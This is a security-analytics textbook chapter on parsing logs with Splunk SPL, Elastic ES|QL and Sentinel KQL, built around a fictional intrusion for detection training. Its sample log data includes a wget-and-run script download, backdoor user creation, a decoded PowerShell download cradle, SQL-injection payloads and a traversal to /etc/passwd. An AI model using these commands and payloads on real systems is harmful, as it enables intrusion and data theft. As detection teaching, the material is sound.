# Chapter 9 — Strings, Regex and Parsing at Search Time

Real logs are messy. You will often have a field that holds a whole sentence, a URL-encoded attack, a base64 blob, or nested JSON. This chapter teaches you to **pull out what you need while you search**.

| Task | SPL | ES\|QL | KQL (Kusto) |
|------|-----|-------|-------------|
| Regex → new fields | `rex field=f "(?<name>...)"` | `GROK f "%{PATTERN:name}"` | `extract(@"re", 1, f)`, `parse kind=regex` |
| Delimiter/template parsing | `rex` (or `extract`) | `DISSECT f "%{a} - %{b}"` | `parse f with a " - " b` |
| All regex matches | `rex max_match=0` | (GROK returns first) | `extract_all(@"re", f)` |
| Regex filter | `regex f="re"` / `where match(f,"re")` | `WHERE f RLIKE "re"` | `where f matches regex "re"` |
| Wildcard filter | `where like(f, "%x%")` | `WHERE f LIKE "*x*"` | `where f contains "x"` / `has` |
| Lower / upper | `lower() upper()` | `TO_LOWER() TO_UPPER()` | `tolower() toupper()` |
| Length | `len()` | `LENGTH()` | `strlen()` |
| Substring | `substr(f, start, len)` (1-based) | `SUBSTRING(f, start, len)` (1-based) | `substring(f, start, len)` (**0-based**) |
| Replace | `replace(f, "re", "new")` | `REPLACE(f, "re", "new")` | `replace_string(f, "old", "new")`, `replace_regex(f, @"re", "new")` |
| Split | `split(f, ",")` → multivalue | `SPLIT(f, ",")` → multivalue | `split(f, ",")` → dynamic array |
| Join strings | `a.b` or `a." ".b` / `mvjoin()` | `CONCAT(a, " ", b)` / `MV_CONCAT()` | `strcat(a, " ", b)` / `strcat_array()` |
| Trim | `trim()` | `TRIM()` | `trim(@"\s", f)` |
| URL decode | `urldecode()` | — (match encoded text) | `url_decode()` |
| Base64 decode | app (e.g. DECRYPT2) | `FROM_BASE64()` | `base64_decode_tostring()` |
| JSON | `spath` / `KV_MODE=json` | already fields (ingest) | `parse_json()`, `f.key`, `bag_unpack` |
| Multivalue expand | `mvexpand` | `MV_EXPAND` | `mv-expand` |

> **Regex engines differ.** SPL and KQL use PCRE/RE2-style regex (`\d`, `\s`, `\b`, `(?i)`). ES|QL `RLIKE` and Lucene use **Lucene regular expressions**, which support no `\d`/`\s`/`\b` shortcuts, no `(?i)` flag, and must match the **whole** string. In ES|QL, prefer `LIKE` with wildcards and `TO_LOWER()`, or `GROK`, which uses normal regex inside patterns.

---

## 9.1 Extract fields with a regex: what did the attacker run with sudo?

The raw line: `deploy : TTY=pts/0 ; PWD=/home/deploy ; USER=root ; COMMAND=/usr/bin/wget http://192.0.2.50/x.sh -O /tmp/x.sh`

**Splunk: `rex`**

```spl
index=linux sourcetype=linux_secure "COMMAND="
| rex "sudo:\s+(?<sudo_user>\S+) : TTY=\S+ ; PWD=(?<pwd>\S+) ; USER=(?<run_as>\S+) ; COMMAND=(?<cmd>.+)$"
| table _time host sudo_user run_as cmd
| sort _time
```

* `rex` reads `_raw` by default. Use `field=X` to read another field.
* `(?<name>...)` = named group → new field.
* `rex mode=sed "s/old/new/g"` edits text instead of extracting.

**Elastic: `DISSECT`** (fixed delimiters, no regex, fast)

```esql
FROM novatech-linux
| WHERE process.name == "sudo"
| DISSECT message "%{sudo_user} : TTY=%{tty} ; PWD=%{pwd} ; USER=%{run_as} ; COMMAND=%{cmd}"
| KEEP @timestamp, host.name, sudo_user, run_as, cmd
| SORT @timestamp
```

The same with **`GROK`** (regex patterns, more flexible):

```esql
| GROK message "%{USERNAME:sudo_user} : TTY=%{NOTSPACE} ; PWD=%{NOTSPACE:pwd} ; USER=%{USERNAME:run_as} ; COMMAND=%{GREEDYDATA:cmd}"
```

**Sentinel: `parse`** (template) or **`extract`** (regex)

```kql
Syslog
| where ProcessName == "sudo"
| parse SyslogMessage with SudoUser " : TTY=" Tty " ; PWD=" Pwd " ; USER=" RunAs " ; COMMAND=" Cmd
| project TimeGenerated, Computer, SudoUser, RunAs, Cmd
| sort by TimeGenerated asc
```

```kql
// regex alternative, one field at a time
| extend Cmd = extract(@"COMMAND=(.+)$", 1, SyslogMessage)
```

**Result** (filter on `sudo_user = deploy`):

| Time (UTC) | Host | User | As | Command |
|-----------|------|------|----|---------|
| 03-11 02:26:10 | web-prod-01 | deploy | root | `/usr/bin/wget http://192.0.2.50/x.sh -O /tmp/x.sh` |
| 03-11 02:26:25 | web-prod-01 | deploy | root | `/bin/bash /tmp/x.sh` |
| 03-11 02:27:02 | web-prod-01 | deploy | root | `/usr/sbin/useradd -m -s /bin/bash sysupdate` |
| 03-11 02:27:30 | web-prod-01 | deploy | root | `/usr/sbin/usermod -aG sudo sysupdate` |
| 03-11 02:28:05 | web-prod-01 | deploy | root | `/usr/bin/crontab /tmp/cron.txt` |

Download → execute → backdoor user → give it sudo → cron persistence. All 12 of `rahul.verma`'s sudo commands are routine (`systemctl`, `apt update`, `df -h`).

### `parse` vs `extract` vs `rex`: when to use which

| | Best for | Watch out |
|-|---------|-----------|
| KQL `parse ... with` | Fixed text layouts. Very readable | If the text doesn't match, the columns are empty. `*` skips a part. Typed columns: `Port:int` |
| KQL `parse kind=regex` | Regex with several groups | `parse kind=regex flags=i Msg with @"for (?:invalid user )?" User:string " from " IP:string` |
| KQL `extract()` | One value by regex | Returns a string. Add `typeof(int)` as the 4th argument for typed output |
| KQL `extract_all()` | Every match → array | `extract_all(@"(\d+\.\d+\.\d+\.\d+)", Msg)` |
| SPL `rex` | Everything | `max_match=0` for all matches (multivalue) |
| ES\|QL `DISSECT` | Fixed delimiters | No regex, fastest |
| ES\|QL `GROK` | Variable formats | Uses grok patterns (`%{IP}`, `%{NUMBER}`, `%{GREEDYDATA}`) plus custom `(?<name>regex)` |

---

## 9.2 URL decoding and SQL-injection hunting

Attack strings in URLs are **encoded** (`'` → `%27`, space → `%20`). Decode them before you match on them, or match on the encoded form.

**Question: which requests contain SQL-injection patterns, and did any succeed?**

**Splunk**

```spl
index=web sourcetype=access_combined
| eval uri_dec = urldecode(uri)
| regex uri_dec="(?i)(union\s+select|'|\bor\s+\d+=\d+|sleep\(|waitfor\s+delay|extractvalue|order\s+by|\band\s+\d+=\d+)"
| stats count values(status) AS statuses BY clientip useragent
```

**Elastic (ES|QL)**: Lucene regex is limited, so use `LIKE` on the lower-cased **encoded** URL:

```esql
FROM novatech-web
| EVAL u = TO_LOWER(url.original)
| WHERE u LIKE "*%27*" OR u LIKE "*union%20select*" OR u LIKE "*sleep(*"
     OR u LIKE "*waitfor*" OR u LIKE "*order%20by*" OR u LIKE "*%20and%20?=*"
| STATS hits = COUNT(*), statuses = VALUES(http.response.status_code) BY source.ip, user_agent.original
```

Kibana KQL (Discover): `url.original : (*%27* or *UNION%20SELECT* or *SLEEP* or *WAITFOR*)`. Wildcards on keyword fields are **case-sensitive**.

**Sentinel (KQL)**

```kql
NginxAccess
| extend UriDecoded = url_decode(Uri)
| where UriDecoded matches regex @"(?i)(union\s+select|'|\bor\s+\d+=\d+|sleep\(|waitfor\s+delay|extractvalue|order\s+by|\band\s+\d+=\d+)"
| summarize Hits = count(), Statuses = make_set(Status) by ClientIP, UserAgent
```

**Result**

| Client | User agent | Hits | Statuses |
|--------|-----------|-----:|----------|
| 198.51.100.23 | sqlmap/1.8.2#stable (https://sqlmap.org) | 110 | 200, 500 |

A few of the decoded payloads (`table uri_dec`):

```
/products?id=1'
/products?id=1' OR '1'='1
/products?id=1 UNION SELECT username,password FROM users--
/products?id=1 AND SLEEP(5)
/products?id=1;WAITFOR DELAY '0:0:5'--
/products?id=1' AND extractvalue(1,concat(0x7e,version()))--
```

**Path traversal**: same idea, different pattern:

```spl
index=web sourcetype=access_combined
| eval uri_dec = urldecode(uri)
| where like(uri_dec, "%../%") OR like(uri_dec, "%..\\%")
| stats count BY status
```

```kql
NginxAccess
| where url_decode(Uri) has "../" or url_decode(Uri) contains @"..\"
| summarize count() by Status
```

```esql
FROM novatech-web
| WHERE url.original LIKE "*../*" OR TO_LOWER(url.original) LIKE "*..%2f*"
| STATS count = COUNT(*) BY http.response.status_code
```

| Status | count |
|--------|------:|
| 404 | 10 |
| 400 | 9 |
| **200** | **1** |

The one **200** is `/download?file=../../../etc/passwd` (2,847 bytes at 05:40:09). **The file was really served.** That turns "attempted" into "**successful** exploitation" and the severity goes up. Always check the response code and size.

> In SPL `like()`, `%` is the multi-character wildcard and `_` is a single character (SQL style). In the `search` command, `*` is the wildcard.

---

## 9.3 Regex filtering: processes in user-writable folders

Legitimate software usually runs from `C:\Program Files` or `C:\Windows`. Malware often runs from **AppData, Temp, Downloads, or C:\Users\Public**.

```spl
index=windows sourcetype=novatech:sysmon EventID=1
| regex Image="(?i)\\\\(AppData|Users\\\\Public|Temp)\\\\"
| stats count BY host Image
```

(Each backslash is escaped twice: once for the SPL string and once for the regex. `where match(Image, "(?i)appdata|users.public|temp")` avoids most of that.)

```esql
FROM novatech-sysmon
| WHERE event.code == "1"
  AND (TO_LOWER(process.executable) LIKE "*\\\\appdata\\\\*" OR TO_LOWER(process.executable) LIKE "*\\\\users\\\\public\\\\*"
       OR TO_LOWER(process.executable) LIKE "*\\\\temp\\\\*")
| STATS count = COUNT(*) BY host.name, process.executable
```

Kibana KQL: `event.code : "1" and process.executable : (*AppData* or *Public* or *Temp*)`.

```kql
Sysmon_CL
| where EventID == 1
| where Image matches regex @"(?i)\\(AppData|Users\\Public|Temp)\\"
| summarize count() by Computer, Image
```

> KQL **verbatim strings** `@"..."` treat backslashes literally, which is very useful for Windows paths and regex. Without `@`, every `\` must be doubled.

| Host | Image | count |
|------|-------|------:|
| WS-ANITA | `C:\Users\Public\PsExec.exe` | 1 |
| WS-ANITA | `C:\Users\anita.sharma\AppData\Roaming\svchost-upd.exe` | 1 |
| WS-KARAN | `C:\Users\karan.mehta\AppData\Local\Programs\Microsoft VS Code\Code.exe` | 2 |

VS Code installs per-user into AppData, so it is a **known false positive** and should go on an **allow-list**. A process named **svchost** running from AppData is a big red flag: the real `svchost.exe` only lives in `C:\Windows\System32`. This trick is **masquerading** (T1036.005).

---

## 9.4 String functions: finding DNS tunnelling

DNS tunnelling hides data in **long, random sub-domains** of one attacker domain. To find it, compute **query length** and group by the **registered domain** (the last two labels).

**Splunk**

```spl
index=network sourcetype=novatech:dns
| eval parts = split(query, ".")
| eval reg_domain = mvjoin(mvindex(parts, -2, -1), ".")
| eval qlen = len(query)
| stats count AS queries dc(query) AS unique_names avg(qlen) AS avg_len max(qlen) AS max_len BY reg_domain
| eval avg_len = round(avg_len, 1)
| sort - avg_len | head 5
```

* `split()` makes a **multivalue** field. `mvindex(mv, -2, -1)` takes the last two values. `mvjoin()` glues them back together.
* (The simple "last two labels" rule is wrong for `co.in` / `co.uk`. Real deployments use a public-suffix list, for example Splunk's URL Toolbox app `ut_parse` or the Elastic `registered_domain` processor.)

**Elastic (ES|QL)**: our ingest already filled `dns.question.registered_domain`. Doing it by hand:

```esql
FROM novatech-dns
| EVAL parts = SPLIT(dns.question.name, ".")
| EVAL reg_domain = MV_CONCAT(MV_SLICE(parts, -2, -1), ".")
| EVAL qlen = LENGTH(dns.question.name)
| STATS queries = COUNT(*), unique_names = COUNT_DISTINCT(dns.question.name),
        avg_len = AVG(qlen), max_len = MAX(qlen) BY reg_domain
| EVAL avg_len = ROUND(avg_len, 1)
| SORT avg_len DESC
| LIMIT 5
```

**Sentinel (KQL)**

```kql
DnsEvents
| extend Parts = split(Name, ".")
| extend RegDomain = strcat_array(array_slice(Parts, -2, -1), ".")
| extend QLen = strlen(Name)
| summarize Queries = count(), UniqueNames = dcount(Name), AvgLen = round(avg(QLen), 1), MaxLen = max(QLen) by RegDomain
| top 5 by AvgLen
```

**Result**

| Registered domain | Queries | Unique names | Avg length | Max length |
|-------------------|--------:|-------------:|-----------:|-----------:|
| **cloudsync-dns.net** | 300 | **300** | **67.2** | 76 |
| indiatimes.com | 75 | 1 | 27.0 | 27 |
| microsoftonline.com | 80 | 1 | 25.0 | 25 |
| office365.com | 87 | 1 | 21.0 | 21 |
| googleapis.com | 96 | 1 | 21.0 | 21 |

Normal domains: many queries for **one** name. Tunnel: **every query unique** (300/300) and very long. A good rule is "> 50 unique sub-domains of one domain, average length > 40". Add **entropy** (randomness) for extra confidence (URL Toolbox `ut_shannon` in Splunk, custom functions elsewhere).

---

## 9.5 Decoding base64 PowerShell

`powershell -enc <base64>` hides the real command. The encoding is **base64 of UTF-16LE text**.

**Step 1: extract the encoded part** (same idea in all three):

```spl
index=windows sourcetype=novatech:winsec EventID=4688 CommandLine="*-enc*"
| rex field=CommandLine "(?i)-e(nc|ncodedcommand)?\s+(?<enc>[A-Za-z0-9+/=]{20,})"
| table _time host CommandLine enc
```

```esql
FROM novatech-windows
| WHERE event.code == "4688" AND process.command_line LIKE "*-enc *"
| GROK process.command_line "%{DATA}-enc %{NOTSPACE:enc}"
| EVAL decoded = FROM_BASE64(enc)
| KEEP @timestamp, host.name, enc, decoded
```

```kql
SecurityEvent
| where EventID == 4688 and CommandLine has_any ("-enc", "-encodedcommand", "-e ")
| extend Enc = extract(@"(?i)-e(?:nc|ncodedcommand)?\s+([A-Za-z0-9+/=]{20,})", 1, CommandLine)
| extend Decoded = replace_regex(base64_decode_tostring(Enc), @"\x00", "")
| project TimeGenerated, Computer, SubjectUserName, Decoded
```

**Step 2: decode.**

* **KQL:** `base64_decode_tostring()` gives `I\0E\0X\0...` because UTF-16LE puts a zero byte after each ASCII character. `replace_regex(..., @"\x00", "")` removes the zeros.
* **ES|QL:** `FROM_BASE64()` decodes (the zero bytes show up as gaps or odd characters).
* **Splunk:** core SPL has no base64 function. Analysts install an app such as **DECRYPT2** (`| decrypt field=enc atob emit('decoded')`) or paste the blob into **CyberChef** ("From Base64" → "Decode text: UTF-16LE"). That is a perfectly good interview answer.

**Decoded result:**

```powershell
IEX (New-Object Net.WebClient).DownloadString('http://cdn-update-svc.com/a.ps1')
```

`IEX` (Invoke-Expression) + `DownloadString` = **download and run in memory** (a "download cradle"). New IOC: `cdn-update-svc.com`. Your next searches are the DNS logs (who else resolved it?) and the firewall logs (what IP did it go to?).

---

## 9.6 Nested JSON: where did each user sign in from?

`SigninLogs` has nested objects (`LocationDetails.city`, `LocationDetails.geoCoordinates.latitude`).

**Splunk**: `KV_MODE=json` already created dotted fields. `spath` does it explicitly, or for a sub-path:

```spl
index=cloud sourcetype=novatech:signin ResultType=0
| spath path=LocationDetails.city output=city
| spath path=LocationDetails.countryOrRegion output=country
| stats values(city) AS cities dc(country) AS countries BY UserPrincipalName
```

**Elastic**: nested JSON is already object fields (`source.geo.city_name`). ES|QL just uses them:

```esql
FROM novatech-signin
| WHERE event.outcome == "success"
| STATS cities = VALUES(source.geo.city_name), countries = COUNT_DISTINCT(source.geo.country_iso_code) BY user.name
```

**Sentinel**: `LocationDetails` is a **dynamic** column. Use dot notation and cast with `tostring()`/`toreal()`:

```kql
SigninLogs
| where ResultType == "0"
| extend City = tostring(LocationDetails.city), Country = tostring(LocationDetails.countryOrRegion)
| summarize Cities = make_set(City), Countries = dcount(Country) by UserPrincipalName
```

| User | Cities | Countries |
|------|--------|----------:|
| admin.it@ | Bengaluru | 1 |
| **anita.sharma@** | **Bengaluru, Amsterdam** | **2** |
| karan.mehta@ | Bengaluru, Mumbai | 1 |
| priya.nair@ | Bengaluru | 1 |
| rahul.verma@ | Bengaluru | 1 |
| sneha.iyer@ | Bengaluru | 1 |

Karan's Mumbai login is a normal mobile login inside India. Anita's **Amsterdam** login needs a closer look (Chapter 10 shows it is physically impossible).

**More dynamic-type tools in KQL:**

```kql
| extend Loc = parse_json(LocationDetailsAsString)   // when JSON arrives as a string
| evaluate bag_unpack(DeviceDetail)                   // every key becomes a column
| mv-expand Item = SomeArray                          // one row per array element
| extend Keys = bag_keys(DeviceDetail)
```

---

## 9.7 Multivalue fields: lists inside one field

**Question: which source touched the most distinct ports (port scan)?**

```spl
index=network sourcetype=novatech:fw
| stats values(dst_port) AS ports BY src_ip
| eval port_count = mvcount(ports)
| sort - port_count | head 3
| eval sample = mvjoin(mvindex(ports, 0, 9), ",")
| table src_ip port_count sample
```

```esql
FROM novatech-firewall
| STATS ports = VALUES(destination.port) BY source.ip
| EVAL port_count = MV_COUNT(ports)
| SORT port_count DESC
| LIMIT 3
| KEEP source.ip, port_count
```

```kql
CommonSecurityLog
| summarize Ports = make_set(DestinationPort) by SourceIP
| extend PortCount = array_length(Ports)
| top 3 by PortCount
| project SourceIP, PortCount, Sample = array_slice(Ports, 0, 9)
```

| Source | Distinct ports |
|--------|---------------:|
| **198.51.100.150** | **401** |
| 10.10.2.21 | 3 |
| 10.10.2.25 | 2 |

(Simpler: `dc(dst_port)` / `dcount()` / `COUNT_DISTINCT()`. The multivalue version also gives you the actual list for the ticket.)

**Expanding** a multivalue into rows, for example the privileges in event 4672:

```spl
index=windows EventID=4672 | makemv delim=" " PrivilegeList | mvexpand PrivilegeList | stats count BY PrivilegeList
```

```kql
SecurityEvent | where EventID == 4672 | mv-expand Priv = split(PrivilegeList, " ") to typeof(string) | summarize count() by Priv
```

```esql
FROM novatech-windows | WHERE event.code == "4672"
| EVAL priv = SPLIT(winlog.event_data.PrivilegeList, " ") | MV_EXPAND priv | STATS count = COUNT(*) BY priv
```

---

## 9.8 XML inside a field (Windows `Event` table)

In Sentinel, many Windows logs (System, Sysmon) arrive in the `Event` table with an XML `EventData` column:

```kql
Event
| where EventID == 7045
| extend X = parse_xml(EventData)
| mv-apply D = X.EventData.Data on (
    summarize Bag = make_bag(bag_pack(tostring(D["@Name"]), tostring(D["#text"])))
  )
| evaluate bag_unpack(Bag)
| project TimeGenerated, Computer, ServiceName, ImagePath, AccountName
```

| TimeGenerated | Computer | ServiceName | ImagePath | AccountName |
|---------------|----------|-------------|-----------|-------------|
| 2026-03-11 10:30:07 | WIN-FS01 | PSEXESVC | %SystemRoot%\PSEXESVC.exe | LocalSystem |

`PSEXESVC` is the service that **PsExec** installs on the target. That is the lateral-movement proof on the receiving side. (In Splunk, XML events can be parsed with `| spath` or `| xmlkv`. In Elastic, Winlogbeat/Agent already turns XML into `winlog.event_data.*` fields.)

---

## 9.9 Practice

1. Extract the user name and source IP from every `Invalid user` line and count by IP.
2. Find every DNS query longer than 50 characters. *(300, all from 10.10.2.21)*
3. From Sysmon EventID 1, build a `process_name` field from `Image` (text after the last `\`) and list the rarest 5.
4. Decode the URL `/download?file=..%2f..%2f..%2fetc%2fpasswd`. How many requests used `%2f`-encoded traversal?
5. Split `Account` (`NOVATECH\anita.sharma`) into domain and user in each language.

### Remember it

```
Extract   SPL  | rex "user=(?<user>\S+)"         ES|QL | GROK msg "user=%{NOTSPACE:user}"
          KQL  | extend user = extract(@"user=(\S+)", 1, msg)   or   | parse msg with * "user=" user " " *
Template  ES|QL | DISSECT msg "%{a} : %{b}"      KQL  | parse msg with a " : " b
Decode    SPL urldecode()       KQL url_decode(), base64_decode_tostring()     ES|QL FROM_BASE64()
JSON      SPL spath / KV_MODE   KQL tostring(col.key), parse_json(), bag_unpack  ES|QL fields already exist
Lists     SPL split/mvindex/mvcount/mvexpand   ES|QL SPLIT/MV_SLICE/MV_COUNT/MV_EXPAND   KQL split/array_slice/array_length/mv-expand
```
